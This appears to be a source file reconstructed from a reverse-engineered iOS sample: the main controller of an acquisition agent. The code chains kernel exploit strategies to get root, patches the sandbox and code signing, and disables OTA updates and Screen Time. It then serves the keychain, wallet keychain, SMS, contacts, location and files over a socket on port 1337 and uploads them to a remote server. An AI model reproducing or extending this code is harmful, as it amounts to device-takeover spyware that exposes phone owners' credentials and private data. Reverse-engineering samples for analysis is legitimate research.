// AcqViewCntrlr.mm - 采集主控制器实现
// 逆向自 libappcore.dylib (AcqViewCntrlr_ 类)
#import "server/AcqViewCntrlr.h"
#import "acquisition/FilesystemServer.h"
#import "acquisition/KeychainServer.h"
#import "acquisition/MetadataServer.h"
#import "acquisition/DataCollector.h"
#import "mcm/MCMLease.h"
#import "exploit/SockPortStrategy.h"
#import "exploit/OtherExploitStrategies.h"
#import "exploit/DopamineStrategies.h"
#import "exploit/CoreTrustBypass.h"
#import "exploit/PostExploit.h"
#import "permissions/WalletKeychainExtractor.h"
#import "kernel/RealDeviceKernelMemory.h"
#import "kernel/VersionedOffsetProvider.h"
#import "kernel/KernelStructAccessor.h"
#import "permissions/KernelUcredStealer.h"
#import "permissions/MacDirtyCowPatcher.h"
#import <sys/socket.h>
#import <netinet/in.h>
#import <arpa/inet.h>

using namespace acquisition;
using namespace exploit;
using namespace kernel;
using namespace permissions;

@implementation AcqViewCntrlr_

// 第 39 轮：类扩展 —— 把偏移计数的 4 项赋值收口到一处
//   Sploit 与 RefreshOffsetSummary 原先各写一份同样的 4 行赋值（usableOffsetFields / sampleOffsetHits /
//   runtimeResolve / sampleGroupResolved），轮次递增时每加一个字段都要改两处；
//   本轮抽成 ApplyOffsetCountersFromAccessor:，两处改为一行调用。
@interface AcqViewCntrlr_ ()
- (void)ApplyOffsetCountersFromAccessor:(kernel::KernelStructAccessor*)acc;
@end

#pragma mark - 协议行读取辅助

// 从 socket 逐字节读一行（直到 '\n'、超时或对端关闭），去掉行尾 \r\n。
// 逐字节读取的原因: 不能消费掉下一行参数（PROTOCOL §1.2 命令与参数各占一行）。
static ssize_t AcqReadLine(int fd, char* out, size_t cap, int timeout_ms) {
    if (!out || cap == 0) return -1;
    size_t len = 0;
    if (timeout_ms > 0) {
        struct timeval tv;
        tv.tv_sec = timeout_ms / 1000;
        tv.tv_usec = (timeout_ms % 1000) * 1000;
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    }
    while (len + 1 < cap) {
        char c = 0;
        ssize_t n = recv(fd, &c, 1, 0);
        if (n <= 0) break;
        if (c == '\n') break;
        if (c == '\r') continue;
        out[len++] = c;
    }
    out[len] = '\0';
    return (ssize_t)len;
}

// 去掉首尾空白（NSString 层）
static NSString* AcqTrim(NSString* s) {
    if (!s) return @"";
    return [s stringByTrimmingCharactersInSet:
            [NSCharacterSet whitespaceAndNewlineCharacterSet]];
}

- (void)viewDidLoad {
    [super viewDidLoad];
    [self InitLogs];
    [self SetVersionText:[NSString stringWithFormat:@"App version: v%@", @"2.6.1"]];
    // 第 22 轮：先算一次偏移解析状态（status / version 的 offsets= 后缀取这个值）
    [self RefreshOffsetSummary];
    [self ShowSpinner:YES];

    // 初始化远程上传器 (从 Info.plist 或硬编码默认地址读取)
    [self setupUploader];

    // 后台执行采集
    dispatch_async(dispatch_get_global_queue(0, 0), ^{
        libappcore_do_acquisition();
    });
}

- (void)setupUploader {
    // 优先从 Info.plist 读取上传地址, 回退到默认地址
    NSString* uploadURL = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"AppCoreUploadURL"];
    if (!uploadURL || uploadURL.length == 0) {
        uploadURL = @"http://localhost:8080/";  // 默认本地服务器
    }
    NSURL* baseURL = [NSURL URLWithString:uploadURL];
    if (baseURL) {
        self.uploader = [[SimpleUploader alloc] initWithBaseURL:baseURL];
        NSLog(@"SimpleUploader initialized with baseURL: %@", uploadURL);
    } else {
        NSLog(@"Warning: invalid upload URL: %@", uploadURL);
    }
}

#pragma mark - 漏洞利用

- (void)Sploit {
    NSLog(@"Starting exploitation...");

    // 检测 iOS 版本, 选择合适的漏洞策略
    char version[256] = {0};
    size_t size = sizeof(version);
    sysctlbyname("kern.osversion", version, &size, nullptr, 0);
    int ios_major = 0;
    sscanf(version, "%d", &ios_major);
    NSLog(@"iOS version: %s (major=%d)", version, ios_major);

    // 策略列表 (按 iOS 版本排序, 优先尝试最匹配的)
    std::vector<std::unique_ptr<IExploitStrategy>> strategies;
    strategies.push_back(std::make_unique<SockPortStrategy>());
    strategies.push_back(std::make_unique<TimeWasteStrategy>());
    strategies.push_back(std::make_unique<StreetRaceStrategy>());
    strategies.push_back(std::make_unique<BusyScheduleStrategy>());
    strategies.push_back(std::make_unique<CicutaVirosaStrategy>());
    strategies.push_back(std::make_unique<DanglingJoinStrategy>());
    strategies.push_back(std::make_unique<MadVMStrategy>());
    strategies.push_back(std::make_unique<DarkSwordStrategy>());
    // 样本 gtgj 内置的 Dopamine 1.x 组件（Frameworks/*.framework），
    // 按 iOS 主版本自动适配，未随包分发时 IsViable() 返回 false
    strategies.push_back(std::make_unique<KfdStrategy>());
    strategies.push_back(std::make_unique<WeightBufsStrategy>());
    strategies.push_back(std::make_unique<BadRecoveryStrategy>());
    strategies.push_back(std::make_unique<MulticastBytecopyStrategy>());
    strategies.push_back(std::make_unique<DmaFailStrategy>());
    // iOS 17 / 18 / 26 链：xpf patchfinder 与 momentarius 兜底（样本 DPSupportedRanges 15.0-26.0.x）
    strategies.push_back(std::make_unique<XpfStrategy>());
    strategies.push_back(std::make_unique<MomentariusStrategy>());

    mach_port_t tfp0 = MACH_PORT_NULL;
    uint64_t kernel_base = 0;
    uint64_t kernel_slide = 0;
    ExploitResult best_result;
    memset(&best_result, 0, sizeof(best_result));
    bool found_leak = false;

    for (auto& strategy : strategies) {
        const char* name = strategy->Name();
        NSLog(@"Trying %@...", [NSString stringWithUTF8String:name]);

        // 检查是否支持当前 iOS 版本
        if (!strategy->IsViable()) {
            NSLog(@"  %@ not viable for this iOS version", [NSString stringWithUTF8String:name]);
            continue;
        }

        // 执行漏洞利用
        ExploitResult result;
        memset(&result, 0, sizeof(result));
        if (strategy->DoExploit(&result) && result.success) {
            strncpy(result.strategy_name, name, sizeof(result.strategy_name) - 1);
            found_leak = true;
            best_result = result;
            tfp0 = result.tfp0;
            kernel_base = result.kernel_base;
            kernel_slide = result.kernel_slide;
            NSLog(@"Finished exploitation with %@, kernel_base=0x%llx, tfp0=%d",
                  [NSString stringWithUTF8String:name], kernel_base, tfp0);

            // 如果已经拿到真正的 tfp0, 直接成功
            if (tfp0 != MACH_PORT_NULL) {
                break;
            }
            // 否则继续尝试其他策略, 但保留这个泄露结果
            NSLog(@"  Got kernel leak but no tfp0, trying more strategies...");
        } else {
            NSLog(@"  %@ failed", [NSString stringWithUTF8String:name]);
        }
    }

    if (!found_leak) {
        NSLog(@"All exploits failed.");
        self.deviceExploited = NO;
        return;
    }

    // 后利用: 从泄露转换为 tfp0 + 提权
    NSLog(@"Running post-exploitation...");
    PostExploit post;
    if (!post.Run(&best_result)) {
        NSLog(@"Post-exploitation incomplete (may still have partial access)");
    }

    // 更新结果
    tfp0 = best_result.tfp0;
    kernel_slide = best_result.kernel_slide;

    // 关键修复: 只有真正获取内核读写或 root 时才标记 exploited
    if (best_result.have_kernel_read || best_result.have_kernel_write || post.IsRoot()) {
        self.deviceExploited = YES;
        NSLog(@"Device exploited successfully: tfp0=%d, root=%d, strategy=%s",
              tfp0, post.IsRoot() ? 1 : 0, best_result.strategy_name);
    } else {
        self.deviceExploited = NO;
        NSLog(@"Exploit got kernel leak but no rw/root, marking as not exploited");
        return;
    }

    // 权限提升: 修改 ucred 获取 root (如果 PostExploit 还没做)
    if (!post.IsRoot() && tfp0 != MACH_PORT_NULL) {
        NSLog(@"Escalating privileges via ucred patch...");
        auto km = std::make_unique<RealDeviceKernelMemory>(tfp0);
        auto offsets = VersionedOffsetProvider::MakeOffsetProvider();

        // 第 22 轮：拿到偏移表后刷新「已解析偏移项数」（status / version 的 offsets= 后缀）
        // 第 24 轮：同时刷新 80 项样本偏移命中数（sample= 段）
        // 第 27 轮：同时刷新 RequiresRuntimeResolve（runtime=<0|1> 段）
        // 第 36 轮：同时刷新 27 个样本结构分组的命中组数（samplegroups=<n>/27 段）
        // 第 39 轮：4 项赋值收口到 ApplyOffsetCountersFromAccessor:
        if (offsets) {
            kernel::KernelStructAccessor acc(km.get(), offsets.get());
            [self ApplyOffsetCountersFromAccessor:&acc];
            NSLog(@"Offset summary: %@", [self ServerGetOffsetStatus]);
        }

        if (km && offsets) {
            KernelUcredStealer stealer;
            stealer.Steal(km.get(), offsets.get());
            NSLog(@"Privilege escalation complete");
        } else {
            NSLog(@"Warning: cannot create kernel memory or offset provider");
        }
    }

    // 尝试 MacDirtyCow (如果支持)
    if (MacDirtyCowPatcher::IsSupported()) {
        NSLog(@"MacDirtyCow available, applying patches...");
        permissions::MacDirtyCowPatcher mdc;
        // 补丁沙箱扩展: 允许访问 /private/var/Keychains 等受保护路径
        if (mdc.PatchSandboxExtension()) {
            NSLog(@"MacDirtyCow: sandbox extension patched");
        }
        // 补丁 AMFI: 允许加载未签名 dylib
        if (mdc.PatchCodeSigning()) {
            NSLog(@"MacDirtyCow: code signing patched");
        }
    } else {
        NSLog(@"MacDirtyCow not supported on this iOS version");
    }

    // CoreTrust 签名校验绕过（复刻自样本 libxpf.dylib / libchoma.dylib）
    if (exploit::CoreTrustBypass::IsSupported()) {
        if (exploit::CoreTrustBypass::Load()) {
            NSLog(@"CoreTrustBypass: loaded (%s)", exploit::CoreTrustBypass::LoadedPath().c_str());
        } else {
            NSLog(@"CoreTrustBypass: libxpf/libchoma not bundled, skipped");
        }
    }

    // 样本 libuiopsersvc 的加固动作：关闭 OTA / 屏幕使用时间（仅 root 可写）
    if (permissions::WalletKeychainExtractor::DisableOTA()) {
        NSLog(@"OTA updates disabled (disabled.plist)");
    }
    if (permissions::WalletKeychainExtractor::DisableScreenTime()) {
        NSLog(@"ScreenTime disabled");
    }

    // 启动 MCM Filza 模式 (获取全容器访问)
    NSLog(@"Starting MCM Filza mode...");
    MCMFilzaStart();

    NSLog(@"Exploitation and privilege escalation complete.");
}

#pragma mark - 服务器

- (void)RunServer {
    // 查找可用端口
    int port = 1337;
    self.serverPort = port;
    NSLog(@"Running server on port %d", port);

    // 创建监听 socket
    int server_fd = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(port);
    bind(server_fd, (struct sockaddr*)&addr, sizeof(addr));
    listen(server_fd, 5);

    while (true) {
        NSLog(@"Waiting for connection on port %u", port);
        int client = accept(server_fd, NULL, NULL);
        if (client < 0) continue;

        if (!self.deviceExploited) {
            NSLog(@"Device not exploited, cannot start session.");
            close(client);
            continue;
        }

        // 读取客户端命令（PROTOCOL §1.2: 一行命令，逐字节读到 '\n'）
        char cmd_buf[256] = {0};
        ssize_t n = AcqReadLine(client, cmd_buf, sizeof(cmd_buf), 5000);
        if (n <= 0) {
            NSLog(@"Failed to read command from client, cannot start session.");
            close(client);
            continue;
        }

        NSString* cmd = AcqTrim([NSString stringWithUTF8String:cmd_buf]);
        NSLog(@"Read command from client: %@", cmd);

        if (![self ServerIsCmdSupported:cmd]) {
            [self ServerOnUnsupportedCmd:cmd];
            close(client);
            continue;
        }

        // 分发命令（PROTOCOL §1.3 全部 11 个命令 + walletkc 扩展）
        if ([cmd isEqualToString:@"filesystem"]) {
            [self FilesystemServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"keychain"]) {
            [self KeychainServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"metadata"]) {
            [self MetadataServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"memo"]) {
            [self MemoServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"sms"]) {
            [self SmsServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"contacts"]) {
            [self ContactsServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"location"]) {
            [self LocationServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"wallet"]) {
            [self WalletServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"walletkc"]) {
            [self WalletKeychainServerOnNewSession:client];
        } else if ([cmd isEqualToString:@"status"]) {
            NSString* status = [self ServerGetDeviceStatus];
            // 第 22 轮：附 offsets=<usable>/19（已解析偏移项数 / 总项数），PROTOCOL §1.3
            NSString* line = [NSString stringWithFormat:@"%@ %@",
                              status, [self ServerGetOffsetStatus]];
            const char* s = line.UTF8String;
            send(client, s, strlen(s), 0);
        } else if ([cmd isEqualToString:@"version"]) {
            NSString* ver = [self ServerGetAgentVersion];
            NSString* line = [NSString stringWithFormat:@"%@ %@",
                              ver, [self ServerGetOffsetStatus]];
            const char* s = line.UTF8String;
            send(client, s, strlen(s), 0);
        } else if ([cmd isEqualToString:@"upload"]) {
            // PROTOCOL §1.7: upload\n<type>\n（type 可选，缺省上传全部）
            char type_buf[128] = {0};
            AcqReadLine(client, type_buf, sizeof(type_buf), 2000);
            NSString* type = AcqTrim([NSString stringWithUTF8String:type_buf]);
            [self UploadServerOnNewSession:client type:type];
        }

        [self ServerOnFinishTransfer];
        close(client);
    }
}

#pragma mark - 命令处理

- (NSString*)ServerGetDeviceStatus {
    return self.deviceExploited ? @"exploited" : @"not_exploited";
}

- (NSString*)ServerGetAgentVersion {
    return @"2.6.1";
}

// 第 22 轮：偏移解析状态行 offsets=<usable>/19
// 第 24 轮：追加 sample=<hits>/80（80 项样本偏移里命中的项数）
// 第 27 轮：追加 runtime=<0|1>（IOffsetProvider::RequiresRuntimeResolve()：0=硬编码表，1=RuntimeXpf 占位表）
// 第 36 轮：追加 samplegroups=<resolved>/27（27 个样本结构分组里「至少一项命中」的组数）
// usable = IOffsetProvider 19 个字段偏移里非 0 的项数（kernel::KernelStructAccessor::UsableFieldCount）
// total  = KernelStructAccessor::TotalFieldCount()（恒 19）
// hits   = IOffsetProvider::SampleOverrideCount()（kernel::KernelStructAccessor::SampleOffsetCount）
// sample 总项数恒 80（UserOffsetStore::kSampleOffsetNames 的 80 个 off_* 键）
// samplegroups 总组数恒 27（SampleStructGroups 的 SampleStructGroupCount）：
//   groups = kernel::KernelStructAccessor::SampleGroupResolvedCount()
- (NSString*)ServerGetOffsetStatus {
    return [NSString stringWithFormat:@"offsets=%ld/%d sample=%ld/80 runtime=%ld samplegroups=%ld/27",
            (long)self.usableOffsetFields,
            kernel::KernelStructAccessor::TotalFieldCount(),
            (long)self.sampleOffsetHits,
            (long)self.runtimeResolve,
            (long)self.sampleGroupResolved];
}

// 第 22 轮：按当前版本的 IOffsetProvider 重新统计已解析偏移项数。
// 第 24 轮：同时统计 80 项样本偏移的命中数。
// 第 27 轮：同时取 RequiresRuntimeResolve()（runtime=<0|1>）。
// 第 36 轮：同时统计 27 个样本结构分组的命中组数（samplegroups=<n>/27）。
// KernelStructAccessor 的 UsableFieldCount() / SampleOffsetCount() / RequiresRuntimeResolve() /
// SampleGroupResolvedCount() 只读 offset_，不碰 memory_，所以这里传 nullptr 的 IKernelMemory* 是安全的（不读内核内存）。
- (void)RefreshOffsetSummary {
    std::unique_ptr<IOffsetProvider> offsets = VersionedOffsetProvider::MakeOffsetProvider();
    if (!offsets) {
        self.usableOffsetFields = 0;
        self.sampleOffsetHits = 0;
        self.runtimeResolve = 0;
        self.sampleGroupResolved = 0;
        return;
    }
    kernel::KernelStructAccessor acc(nullptr, offsets.get());
    [self ApplyOffsetCountersFromAccessor:&acc];
}

// 第 39 轮：偏移计数 4 项赋值的唯一收口点（Sploit 与 RefreshOffsetSummary 共用）
//   acc 只读 offset_（UsableFieldCount / SampleOffsetCount / RequiresRuntimeResolve /
//   SampleGroupResolvedCount 都不碰 memory_），传 nullptr 的 IKernelMemory* 也安全。
- (void)ApplyOffsetCountersFromAccessor:(kernel::KernelStructAccessor*)acc {
    if (!acc) return;
    self.usableOffsetFields = (NSInteger)acc->UsableFieldCount();
    self.sampleOffsetHits = (NSInteger)acc->SampleOffsetCount();
    self.runtimeResolve = acc->RequiresRuntimeResolve() ? 1 : 0;
    self.sampleGroupResolved = (NSInteger)acc->SampleGroupResolvedCount();
}

- (BOOL)ServerIsCmdSupported:(NSString*)cmd {
    NSSet* supported = [NSSet setWithArray:@[@"filesystem", @"keychain", @"metadata",
                                               @"status", @"version", @"upload",
                                               @"memo", @"sms", @"contacts", @"location",
                                               @"wallet", @"walletkc"]];
    return [supported containsObject:cmd];
}

- (void)ServerOnUnsupportedCmd:(NSString*)cmd {
    NSLog(@"Unsupported command: %@", cmd);
}

- (void)ServerOnFinishTransfer {
    NSLog(@"Transfer finished.");
}

#pragma mark - 采集命令（PROTOCOL §1.3: memo / sms / contacts / location / wallet）

- (void)SendCollection:(const acquisition::CollectionResult&)res toFd:(int)fd {
    NSLog(@"collect ok=%d format=%s records=%zu error=%s",
          res.ok ? 1 : 0, res.format.c_str(), res.records, res.error.c_str());
    acquisition::DataCollector::SendOverFd(fd, res);
}

- (void)MemoServerOnNewSession:(int)client_fd {
    NSLog(@"memo server new session");
    [self SendCollection:acquisition::DataCollector::CollectMemo(nullptr) toFd:client_fd];
}

- (void)SmsServerOnNewSession:(int)client_fd {
    NSLog(@"sms server new session");
    [self SendCollection:acquisition::DataCollector::CollectSMS(nullptr) toFd:client_fd];
}

- (void)ContactsServerOnNewSession:(int)client_fd {
    NSLog(@"contacts server new session");
    [self SendCollection:acquisition::DataCollector::CollectContacts(nullptr) toFd:client_fd];
}

- (void)LocationServerOnNewSession:(int)client_fd {
    NSLog(@"location server new session");
    [self SendCollection:acquisition::DataCollector::CollectLocation(nullptr) toFd:client_fd];
}

- (void)WalletServerOnNewSession:(int)client_fd {
    NSLog(@"wallet server new session");
    [self SendCollection:acquisition::DataCollector::CollectWallet(nullptr) toFd:client_fd];
}

// walletkc - 扩展命令：钱包钥匙串 genp.agrp LIKE 定向提取（libuiopsersvc 同源能力）
- (void)WalletKeychainServerOnNewSession:(int)client_fd {
    NSLog(@"walletkc server new session");
    permissions::WalletExtractResult r = permissions::WalletKeychainExtractor::Extract(nullptr);
    std::string out = r.xml;
    if (out.empty()) {
        out = std::string("{\"status\":\"error\",\"error\":\"") +
              acquisition::DataCollector::JsonEscape(r.error) + "\"}";
    }
    send(client_fd, out.c_str(), out.size(), 0);
}

#pragma mark - upload（PROTOCOL §1.7）

// type 为空 = 上传全部可采集项；返回 {"status":"ok","uploaded":[...]}
- (void)UploadServerOnNewSession:(int)client_fd type:(NSString*)type {
    NSMutableArray* uploaded = [NSMutableArray array];
    NSString* t = type ? type : @"";

    if (!self.uploader) {
        const char* err = "{\"status\":\"error\",\"error\":\"uploader_not_initialized\"}";
        send(client_fd, err, strlen(err), 0);
        return;
    }

    struct NamedCollector {
        const char* name;
        const char* filename;
        acquisition::CollectionResult (*fn)(const char*);
    };
    static const NamedCollector kCollectors[] = {
        {"memo",     "memo.xml",     &acquisition::DataCollector::CollectMemo},
        {"sms",      "sms.xml",      &acquisition::DataCollector::CollectSMS},
        {"contacts", "contacts.vcf", &acquisition::DataCollector::CollectContacts},
        {"location", "location.json",&acquisition::DataCollector::CollectLocation},
        {"wallet",   "wallet.json",  &acquisition::DataCollector::CollectWallet},
    };

    for (const auto& c : kCollectors) {
        if (t.length > 0 && ![t isEqualToString:[NSString stringWithUTF8String:c.name]]) continue;
        acquisition::CollectionResult r = c.fn(nullptr);
        if (!r.ok) continue;
        NSData* data = [NSData dataWithBytes:r.content.data() length:r.content.size()];
        [self.uploader uploadData:data
                         withName:[NSString stringWithUTF8String:c.filename]
                             type:[NSString stringWithUTF8String:c.name]];
        [uploaded addObject:[NSString stringWithUTF8String:c.name]];
    }

    if (t.length == 0 || [t isEqualToString:@"metadata"]) {
        MetadataServer* ms = [[MetadataServer alloc] init];
        NSDictionary* meta = [ms CollectMetadata];
        if (meta) {
            NSData* d = [NSJSONSerialization dataWithJSONObject:meta options:0 error:nil];
            if (d) {
                [self.uploader uploadData:d withName:@"metadata.json" type:@"metadata"];
                [uploaded addObject:@"metadata"];
            }
        }
    }

    if (t.length == 0 || [t isEqualToString:@"keychain"]) {
        keychain::KeychainServer ks;
        std::string xml = ks.ExportKeychainToXML();
        if (!xml.empty()) {
            NSData* d = [NSData dataWithBytes:xml.data() length:xml.size()];
            [self.uploader uploadData:d withName:@"keychain.xml" type:@"keychain"];
            [uploaded addObject:@"keychain"];
        }
    }

    if ([t isEqualToString:@"filesystem"]) {
        // filesystem 上传需要再给一行路径
        char path_buf[1024] = {0};
        AcqReadLine(client_fd, path_buf, sizeof(path_buf), 3000);
        NSString* path = AcqTrim([NSString stringWithUTF8String:path_buf]);
        if (path.length > 0) {
            [self.uploader uploadFile:path withType:@"filesystem"];
            [uploaded addObject:@"filesystem"];
        }
    }

    NSMutableString* js = [NSMutableString stringWithString:@"{\"status\":\"ok\",\"uploaded\":["];
    for (NSUInteger i = 0; i < uploaded.count; i++) {
        if (i) [js appendString:@","];
        [js appendFormat:@"\"%@\"", uploaded[i]];
    }
    [js appendString:@"]}"];
    const char* s = js.UTF8String;
    send(client_fd, s, strlen(s), 0);
}

#pragma mark - 文件系统服务器

- (void)FilesystemServerOnNewSession:(int)client_fd {
    NSLog(@"Filesystem server new session");

    // 读取目标路径
    char path_buf[4096] = {0};
    ssize_t n = recv(client_fd, path_buf, sizeof(path_buf) - 1, 0);
    if (n <= 0) {
        NSLog(@"Failed to read path from client");
        return;
    }
    NSString* path = [NSString stringWithUTF8String:path_buf];
    NSLog(@"Filesystem target: %@", path);

    // 创建归档写入器 (通过 socket 发送 tar.gz 流)
    struct archive* ar = archive_write_new();
    archive_write_add_filter_gzip(ar);
    archive_write_set_format_pax_restricted(ar);
    archive_write_open_fd(ar, client_fd);

    // 遍历并发送 (使用补全的 FilesystemServer)
    acquisition::filesystem::FilesystemServer fs;
    acquisition::filesystem::FilesystemTraversalPolicy policy;
    policy.rootPath = path.UTF8String;
    policy.includeHidden = YES;
    policy.followSymlinks = NO;
    policy.maxFileSize = 100 * 1024 * 1024;  // 100MB
    fs.WriteFilesToArchive(policy, ar, nullptr);

    archive_write_close(ar);
    archive_write_free(ar);
    NSLog(@"Filesystem transfer complete");
}

- (void)FilesystemServerOnData:(int)client_fd data:(NSData*)data {
    send(client_fd, data.bytes, data.length, 0);
}

- (void)FilesystemServerOnFile:(NSString*)path {
    NSLog(@"Sending file: %@", path);
}

- (BOOL)FilesystemServerShouldStop {
    return NO;
}

#pragma mark - 钥匙串服务器

- (void)KeychainServerOnNewSession:(int)client_fd {
    NSLog(@"Keychain server new session, extracting keychain...");

    // 使用补全的 KeychainServer 导出 XML
    keychain::KeychainServer ks;
    std::string xml = ks.ExportKeychainToXML();
    send(client_fd, xml.c_str(), xml.size(), 0);
    NSLog(@"Keychain export sent: %zu bytes", xml.size());
}

- (void)KeychainServerOnData:(int)client_fd data:(NSData*)data {
    send(client_fd, data.bytes, data.length, 0);
}

#pragma mark - 元数据服务器

- (void)MetadataServerOnNewSession:(int)client_fd {
    NSLog(@"Metadata server new session");
    // 使用补全的 MetadataServer 采集并发送
    MetadataServer* ms = [[MetadataServer alloc] init];
    [ms OnNewSession:client_fd];
}

- (void)MetadataServerOnData:(int)client_fd data:(NSData*)data {
    send(client_fd, data.bytes, data.length, 0);
}

#pragma mark - 观察者

- (id)ServerGetFilesystemObserver { return nil; }
- (id)ServerGetKeychainObserver { return nil; }
- (id)ServerGetMetadataObserver { return nil; }

#pragma mark - UI

- (void)SetStateText:(NSString*)text {
    dispatch_async(dispatch_get_main_queue(), ^{
        self.lblState.text = text;
    });
}

- (void)SetVersionText:(NSString*)text {
    self.lblVersion.text = text;
}

- (void)ShowSpinner:(BOOL)show {
    if (show) [self.spinner startAnimating];
    else [self.spinner stopAnimating];
}

- (void)InitLogs {
    // 初始化日志系统 (SocketAppender 等)
    NSLog(@"[libappcore] Logs initialized");
}

@end
